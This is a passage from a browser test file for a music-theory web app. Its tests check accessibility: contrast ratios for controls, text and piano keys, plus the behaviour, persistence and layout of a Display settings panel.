      return { dot: of('#scale-staff .gravity-dot', 'fill'), curve: of('#scale-staff .gravity-curve', 'stroke'), edge: of('#scale-staff .gravity-edge', 'stroke'), ring: of('.voicing .gravity-ring', 'stroke') };
    });
    assert.ok(Object.values(r).every((v) => v >= 3), JSON.stringify(r));
    await page.click('#themeToggle');
  }
  await page.close();
});

// Control edges (David, 2026-12-27; WCAG 1.4.11): the accessibility page
// promises 3:1, so every edge drawn on a control is measured as painted.
for (const theme of ['dark', 'light']) {
  test(`every control's edge stands out at least 3:1 from what is around it (${theme})`, async () => {
    const page = await browser.newPage({ viewport: { width: 1100, height: 900 } });
    page.setDefaultTimeout(5000);
    await page.addInitScript((t) => localStorage.setItem('lce.theme', JSON.stringify(t)), theme);
    const weak = [];
    let measured = 0;
    for (const path of ['/#practice', '/#gravity', '/#learn', '/#reference', '/accessibility.html']) {
      await page.goto('about:blank');
      await page.goto(server.url + path);
      if (path.includes('#')) await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
      const r = await page.evaluate(() => {
        document.querySelectorAll('details').forEach((d) => { d.open = true; });
        const ctx = Object.assign(document.createElement('canvas'), { width: 1, height: 1 }).getContext('2d', { willReadFrequently: true });
        const paint = (colors) => { ctx.clearRect(0, 0, 1, 1); for (const c of colors) { ctx.fillStyle = c; ctx.fillRect(0, 0, 1, 1); } return [...ctx.getImageData(0, 0, 1, 1).data].slice(0, 3); };
        const lum = (rgb) => { const [r, g, b] = rgb.map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
        const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
        const backs = (el) => { const out = []; for (let e = el; e; e = e.parentElement) out.unshift(getComputedStyle(e).backgroundColor); return out; };
        const weak = [];
        let measured = 0;
        // A scale's row is a control too: pressing it chooses the scale.
        for (const el of document.querySelectorAll('button, a, select, input:not([type="checkbox"], [type="range"]), summary, .ladder-row')) {
          const s = getComputedStyle(el);
          if (!el.getClientRects().length || s.visibility !== 'visible' || el.closest('.visually-hidden')) continue;
          if (['Top', 'Right', 'Bottom', 'Left'].some((k) => parseFloat(s[`border${k}Width`]) === 0)) continue;
          measured++;
          const around = backs(el.parentElement);
          const n = ratio(paint([...around, s.backgroundColor, s.borderTopColor]), paint(around));
          if (n < 3) weak.push(`${el.id || el.className || el.tagName} ${n.toFixed(2)}`);
        }
        return { weak: [...new Set(weak)], measured };
      });
      measured += r.measured;
      weak.push(...r.weak.map((w) => `${path} ${w}`));
    }
    assert.ok(measured > 60, `only ${measured} edges measured`);
    assert.deepEqual(weak, []);
    await page.close();
  });
}

test('every piano key is outlined at least 3:1 against its own fill or its neighbor, lit or not', async () => {
  const page = await fresh();
  const weak = await page.evaluate(() => {
    const ctx = Object.assign(document.createElement('canvas'), { width: 1, height: 1 }).getContext('2d', { willReadFrequently: true });
    const paint = (...colors) => { ctx.clearRect(0, 0, 1, 1); for (const c of colors) { ctx.fillStyle = c; ctx.fillRect(0, 0, 1, 1); } return [...ctx.getImageData(0, 0, 1, 1).data].slice(0, 3); };
    const lum = (rgb) => { const [r, g, b] = rgb.map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
    const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
    // Black keys sit on white ones, so each key's outline is measured against white-key fills, plain and lit.
    const whites = [...new Set([...document.querySelectorAll('#keyboard .key-white rect, .keyboard .key-white rect')].map((r) => getComputedStyle(r).fill))];
    const out = [];
    for (const r of document.querySelectorAll('.keyboard .key rect')) {
      const s = getComputedStyle(r);
      for (const w of whites) { const n = ratio(paint(w, s.stroke), paint(w)); if (n < 3) out.push(n.toFixed(2)); }
    }
    return { fills: whites.length, out: [...new Set(out)] };
  });
  assert.equal(weak.fills, 2, 'a plain and a lit white key are both on show');
  assert.deepEqual(weak.out, []);
  await page.close();
});

// The Display panel (David, 2026-12-27).
const EVERYTHING = { contrast: 'high', text: 'larger', space: 'roomy' };
const saveDisplay = (v) => { try { localStorage.setItem('lce.display', JSON.stringify(v)); } catch {} };
const shown = (page) => page.evaluate(() => { const d = document.documentElement.dataset; return { contrast: d.contrast ?? null, text: d.text ?? null, space: d.space ?? null }; });

test('Display panel: opens from the header, works by keyboard, and its choices apply at once and are kept', async () => {
  const { page, problems } = await open();
  assert.equal(await page.isVisible('#display-panel'), false);
  assert.equal(await page.getAttribute('#displayToggle', 'aria-expanded'), 'false');
  assert.equal(await page.getByRole('button', { name: 'Display settings' }).count(), 1);
  await page.click('#displayToggle');
  assert.equal(await page.getAttribute('#displayToggle', 'aria-expanded'), 'true');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'h-display');
  for (const [name, count] of [['Contrast', 2], ['Text size', 3], ['Spacing', 2]]) {
    assert.equal(await page.getByRole('group', { name }).getByRole('radio').count(), count, name);
  }
  assert.deepEqual(await shown(page), { contrast: null, text: null, space: null });
  const size = () => page.evaluate(() => parseFloat(getComputedStyle(document.body).fontSize));
  assert.equal(await size(), 16);
  await page.keyboard.press('Tab'); // Contrast
  await page.keyboard.press('ArrowRight');
  await page.keyboard.press('Tab'); // Text size
  await page.keyboard.press('ArrowRight');
  assert.ok(Math.abs(await size() - 18.4) < 0.1, String(await size()));
  await page.keyboard.press('ArrowRight');
  assert.ok(Math.abs(await size() - 20.8) < 0.1, String(await size()));
  await page.locator('.seg-option', { hasText: 'Roomy' }).click();
  assert.deepEqual(await shown(page), EVERYTHING);
  await page.reload();
  assert.deepEqual(await shown(page), EVERYTHING);
  await page.goto(server.url + '/accessibility.html');
  assert.deepEqual(await shown(page), EVERYTHING);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Display panel: Close, Esc and the Aa button bring back the same button and the same place on the page', async () => {
  const { page } = await open('/#learn');
  for (const close of ['#display-close', 'Escape', '#displayToggle']) {
    await page.evaluate(() => document.querySelector('#view-learn .learn-section:nth-of-type(3)').scrollIntoView());
    const place = () => page.evaluate(() => Math.round(document.querySelector('#view-learn .learn-section:nth-of-type(3)').getBoundingClientRect().top));
    const before = await place();
    await page.click('#displayToggle');
    const seen = await page.evaluate(() => { const r = document.getElementById('h-display').getBoundingClientRect(); return r.top >= document.querySelector('.app-header').getBoundingClientRect().bottom - 1 && r.bottom < innerHeight; });
    assert.ok(seen, 'the panel is in view, clear of the header');
    if (close === 'Escape') await page.keyboard.press('Escape'); else await page.click(close);
    assert.equal(await page.isVisible('#display-panel'), false, close);
    assert.equal(await page.evaluate(() => document.activeElement.id), 'displayToggle', close);
    assert.ok(Math.abs(await place() - before) <= 2, `${close}: ${before} -> ${await place()}`);
  }
  await page.close();
});

test('Display panel: Esc closes it and still stops the sound', async () => {
  const { page } = await open();
  await page.click('#play-scale');
  await playing(page);
  await page.click('#displayToggle');
  await page.keyboard.press('Escape');
  assert.equal(await page.isVisible('#display-panel'), false);
  await page.waitForFunction(() => document.getElementById('stop-bar').hidden);
  await page.close();
});

test('Display panel: contrast follows the device until the reader chooses, and Reset follows it again', async () => {
  const page = await browser.newPage();
  page.setDefaultTimeout(5000);
  await page.emulateMedia({ contrast: 'more' });
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
  assert.equal((await shown(page)).contrast, 'high');
  await page.click('#displayToggle');
  assert.equal(await page.isChecked('input[name="display-contrast"][value="high"]'), true);
  await page.locator('.seg-option', { hasText: 'Standard' }).first().click();
  assert.equal((await shown(page)).contrast, null);
  await page.locator('.seg-option', { hasText: 'Roomy' }).click();
  await page.reload();
  assert.deepEqual(await shown(page), { contrast: null, text: null, space: 'roomy' });
  await page.click('#displayToggle');
  await page.click('#display-reset');
  assert.deepEqual(await shown(page), { contrast: 'high', text: null, space: null });
  assert.equal(await page.isChecked('input[name="display-space"][value="standard"]'), true);
  await page.emulateMedia({ contrast: 'no-preference' });
  await page.waitForFunction(() => !document.documentElement.dataset.contrast);
  assert.equal(await page.isChecked('input[name="display-contrast"][value="standard"]'), true);
  await page.close();
});

test('Display panel: works for the visit when storage is blocked, and says so', async () => {
  const { page, problems } = await open('/', { init: () => { Object.defineProperty(window, 'localStorage', { get() { throw new Error('blocked'); } }); } });
  await page.click('#displayToggle');
  await page.locator('.seg-option', { hasText: 'High' }).click();
  assert.equal((await shown(page)).contrast, 'high');
  assert.match(await page.textContent('#display-saved'), /until you leave/);
  assert.deepEqual(problems, []);
  await page.close();
});

for (const theme of ['dark', 'light']) {
  test(`Display panel: High contrast brings every word to 7:1 (${theme})`, async () => {
    const page = await browser.newPage({ viewport: { width: 1100, height: 900 } });
    page.setDefaultTimeout(5000);
    await page.addInitScript((t) => { localStorage.setItem('lce.theme', JSON.stringify(t)); localStorage.setItem('lce.display', '{"contrast":"high"}'); }, theme);
    const weak = [];
    let measured = 0;
    for (const path of ['/#practice', '/#gravity', '/#learn', '/#reference', '/accessibility.html']) {
      await page.goto('about:blank');
      await page.goto(server.url + path);
      if (path.includes('#')) await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
      if (path === '/#practice') await page.click('#displayToggle');
      const r = await page.evaluate(() => {
        document.querySelectorAll('details').forEach((d) => { d.open = true; });
        const ctx = Object.assign(document.createElement('canvas'), { width: 1, height: 1 }).getContext('2d', { willReadFrequently: true });
        const paint = (colors) => { ctx.clearRect(0, 0, 1, 1); for (const c of colors) { ctx.fillStyle = c; ctx.fillRect(0, 0, 1, 1); } return [...ctx.getImageData(0, 0, 1, 1).data].slice(0, 3); };
        const lum = (rgb) => { const [r, g, b] = rgb.map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
        const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
        const backs = (el) => { const out = []; for (let e = el; e; e = e.parentElement) out.unshift(getComputedStyle(e).backgroundColor); return out; };
        const weak = new Set();
        let measured = 0;
        const walk = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
        while (walk.nextNode()) {
          const el = walk.currentNode.parentElement;
          if (!walk.currentNode.textContent.trim() || el.closest('svg, script, .visually-hidden, .skip, option') || !el.getClientRects().length) continue;
          measured++;
          const around = backs(el);
          const n = ratio(paint([...around, getComputedStyle(el).color]), paint(around));
          if (n < 7) weak.add(`${el.className || el.tagName} ${n.toFixed(2)}`);
        }
        return { weak: [...weak], measured };
      });
      measured += r.measured;
      weak.push(...r.weak.map((w) => `${path} ${w}`));
    }
    assert.ok(measured > 400, `only ${measured} pieces of text measured`);
    assert.deepEqual(weak, []);
    await page.close();
  });
}

test('Display panel: with everything on, every view fits from 320 to 1280 px and nothing in the panel is cut off', async () => {
  const { page, problems } = await open('/', { init: saveDisplay, initArg: EVERYTHING });
  const faults = [];
  for (const width of [320, 390, 700, 1024, 1280]) {
    await page.setViewportSize({ width, height: 844 });
    for (const view of ['practice', 'gravity', 'learn', 'reference']) {
      await page.evaluate((v) => { location.hash = v; }, view);
      await page.waitForFunction((v) => !document.getElementById(`view-${v}`).hidden, view);
      if (!(await page.isVisible('#display-panel'))) await page.click('#displayToggle');
      await page.waitForTimeout(60);
      faults.push(...(await page.evaluate(({ width, view }) => {
        const out = [];
        const root = document.documentElement;
        if (root.scrollWidth > root.clientWidth) out.push(`${view} at ${width}: page scrolls sideways by ${root.scrollWidth - root.clientWidth}`);
        for (const el of document.querySelectorAll('.seg-option')) {
          const r = el.getBoundingClientRect();
          if (r.height < 44 || r.width < 44) out.push(`${el.textContent} at ${width}: ${r.width}x${r.height}`);
          if (el.scrollWidth > el.clientWidth + 1) out.push(`${el.textContent} at ${width}: cut off`);
        }
        const head = document.querySelector('.app-header').getBoundingClientRect().height;
        if (head > 230) out.push(`header at ${width}: ${head}`);
        return out;
      }, { width, view })));
    }
  }
  assert.deepEqual([...new Set(faults)], []);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Display panel: at the largest text size, no letters collide in any of the four Gravity drawings', async () => {
  const { page } = await open('/#gravity', { init: saveDisplay, initArg: EVERYTHING });
  const faults = [];
  for (const width of [320, 900]) {
    await page.setViewportSize({ width, height: 1000 });
    for (const layout of ['circle', 'spiral', 'well', 'hill']) {
      await page.click(`#gravity-layout-${layout}`);
      await page.evaluate(() => document.fonts.ready);
      for (let turn = 0; turn < (layout === 'spiral' ? 12 : 1); turn++) {
        if (turn) await page.click('#gravity-turn-right');
        const r = await page.evaluate(() => {
          const svg = document.querySelector('.gravity-circle');
          // A text box is taller than its letters, so only the middle counts.
          const letters = (e) => { const r = e.getBoundingClientRect(); return { left: r.left, right: r.right, top: r.top + r.height * 0.22, bottom: r.bottom - r.height * 0.2 }; };
          const hit = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom;
          const texts = [...svg.querySelectorAll('text')].filter((e) => e.getClientRects().length).map((e) => ({ text: e.textContent, box: letters(e) }));
          const balls = [...svg.querySelectorAll('.gravity-ring')].map((e) => e.getBoundingClientRect());
          const edge = svg.getBoundingClientRect();
          const out = [];
          texts.forEach((a, i) => {
            texts.slice(i + 1).forEach((b) => { if (hit(a.box, b.box)) out.push(`${a.text} on ${b.text}`); });
            if (balls.some((b) => hit(a.box, b))) out.push(`${a.text} on a ball`);
            if (a.box.left < edge.left || a.box.right > edge.right) out.push(`${a.text} cut off`);
          });
          if (balls.some((b) => b.left < edge.left || b.right > edge.right || b.top < edge.top)) out.push('a ball cut off');
          return { out, count: texts.length };
        });
        assert.ok(r.count >= 24, `${layout}: ${r.count} labels found`);
        faults.push(...r.out.map((o) => `${layout} at ${width}, turn ${turn}: ${o}`));
      }
    }
  }
  assert.deepEqual(faults, []);
  await page.close();
});
